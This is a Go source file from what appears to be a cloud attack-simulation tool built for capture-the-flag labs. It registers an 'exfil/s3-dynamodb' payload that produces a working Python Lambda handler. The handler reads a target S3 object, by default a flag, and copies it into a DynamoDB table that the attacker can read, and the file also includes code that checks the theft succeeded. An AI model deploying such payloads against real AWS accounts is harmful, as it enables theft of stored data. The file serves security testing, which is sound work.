// Unless explicitly stated otherwise all files in this repository are licensed under the Apache-2.0 License.
// This product includes software developed at Datadog (https://www.datadoghq.com/)
// Copyright 2026 Datadog, Inc.

package lambda

import (
	"context"
	"fmt"
	"strings"

	"github.com/aws/aws-sdk-go-v2/aws"
	"github.com/aws/aws-sdk-go-v2/service/dynamodb"
	dynamodbtypes "github.com/aws/aws-sdk-go-v2/service/dynamodb/types"
	"github.com/DataDog/pathrunner/pkg/modules"
	"github.com/DataDog/pathrunner/pkg/payloads"
)

// ExfilS3DynamoDBPayload reads a sensitive object (e.g. a CTF flag) from a
// target S3 bucket and writes it to a DynamoDB exfil table. It is designed for
// restricted execution roles that have S3 read + DynamoDB write permissions
// only (no IAM permissions), such as the lambda-002-to-bucket lab's target
// role. The item shape (pk="exfil", value=<data>) matches the lab's
// demo_attack.sh and the testsuite's flag verification:
// GetItem {pk: "exfil"} → value attribute.
type ExfilS3DynamoDBPayload struct{}

func init() {
	_ = payloads.Register(&ExfilS3DynamoDBPayload{})
}

func (p *ExfilS3DynamoDBPayload) GetName() string {
	return "exfil/s3-dynamodb"
}

func (p *ExfilS3DynamoDBPayload) GetDescription() string {
	return "Read a sensitive object from a target S3 bucket and write it to a DynamoDB exfil table " +
		"(for execution roles with S3 read + DynamoDB write only, e.g. to-bucket labs)"
}

func (p *ExfilS3DynamoDBPayload) GetTags() []string {
	return []string{
		payloads.TagServiceLambda,
		payloads.TagLanguagePython,
		payloads.TagTechniqueExfil,
		payloads.TagTransportResponse,
	}
}

func (p *ExfilS3DynamoDBPayload) GetOptions() []modules.Option {
	return []modules.Option{
		{
			Name:        "TARGET_BUCKET",
			Description: "S3 bucket containing the sensitive object to read (the lab's target bucket)",
			Required:    true,
		},
		{
			Name:        "TARGET_KEY",
			Description: "S3 object key to read (default: flag.txt)",
			Required:    false,
			Default:     "flag.txt",
		},
		{
			Name:        "EXFIL_TABLE",
			Description: "DynamoDB table the execution role can write to, used to exfiltrate the data",
			Required:    true,
		},
		{
			Name:        "EXFIL_PK",
			Description: "Partition key value for the exfil item (default: exfil)",
			Required:    false,
			Default:     "exfil",
		},
	}
}

func (p *ExfilS3DynamoDBPayload) Validate(options map[string]string) error {
	if options["TARGET_BUCKET"] == "" {
		return fmt.Errorf("TARGET_BUCKET is required for exfil/s3-dynamodb payload")
	}
	if strings.HasPrefix(options["TARGET_BUCKET"], "s3://") {
		return fmt.Errorf("TARGET_BUCKET should be the bucket name only, not an S3 URI")
	}
	if options["EXFIL_TABLE"] == "" {
		return fmt.Errorf("EXFIL_TABLE is required for exfil/s3-dynamodb payload")
	}
	return nil
}

// GenerateCode returns the Python Lambda handler source. Parameters are read
// from os.environ (set by the module via CreateFunctionInput.Environment),
// never hardcoded.
func (p *ExfilS3DynamoDBPayload) GenerateCode(options map[string]string) (string, error) {
	return `import json
import os

import boto3


def lambda_handler(event, context):
    """Read the flag object from the target S3 bucket and write it to the
    exfil DynamoDB table, using only the execution role's S3 read +
    DynamoDB write permissions."""
    bucket = os.environ.get('TARGET_BUCKET', '')
    key = os.environ.get('TARGET_KEY', 'flag.txt')
    table = os.environ.get('EXFIL_TABLE', '')
    pk = os.environ.get('EXFIL_PK', 'exfil')

    s3 = boto3.client('s3')
    ddb = boto3.client('dynamodb')

    try:
        obj = s3.get_object(Bucket=bucket, Key=key)
        data = obj['Body'].read().decode('utf-8').strip()

        ddb.put_item(
            TableName=table,
            Item={
                'pk': {'S': pk},
                'value': {'S': data},
            }
        )

        print(f'[+] Exfiltrated {key} from {bucket} to {table} (pk={pk})')
        return {
            'statusCode': 200,
            'body': json.dumps({'message': 'exfiltrated', 'key': key, 'pk': pk}),
        }
    except Exception as e:
        print(f'[-] Exfil failed: {e}')
        return {
            'statusCode': 500,
            'body': json.dumps({'error': str(e)}),
        }
`, nil
}

// ProcessResult passes through the module's result string. The payload is
// event-triggered (DynamoDB stream), so its actual output lands in the exfil
// table rather than the module's result.
func (p *ExfilS3DynamoDBPayload) ProcessResult(result string) (string, error) {
	return result, nil
}

// VerifySuccess checks the exfil table for the written item via
// dynamodb:GetItem, using the module's (starting principal's) credentials.
// The lab grants the starting user dynamodb:GetItem as a helpful permission;
// when that permission is restricted during validation runs, verification
// errors are swallowed (the exfil write still succeeds under the execution
// role).
func (p *ExfilS3DynamoDBPayload) VerifySuccess(ctx context.Context, config aws.Config, options map[string]string) (bool, error) {
	table := options["EXFIL_TABLE"]
	if table == "" {
		return false, nil
	}
	pk := options["EXFIL_PK"]
	if pk == "" {
		pk = "exfil"
	}

	client := dynamodb.NewFromConfig(config)
	result, err := client.GetItem(ctx, &dynamodb.GetItemInput{
		TableName: aws.String(table),
		Key: map[string]dynamodbtypes.AttributeValue{
			"pk": &dynamodbtypes.AttributeValueMemberS{Value: pk},
		},
	})
	if err != nil {
		// AccessDenied (restricted helpful permissions) or missing table
		// permissions — not a payload failure.
		return false, nil
	}
	if result.Item == nil {
		return false, nil
	}
	item, ok := result.Item["value"]
	if !ok {
		return false, nil
	}
	if s, ok := item.(*dynamodbtypes.AttributeValueMemberS); ok && s.Value != "" {
		return true, nil
	}
	return false, nil
}
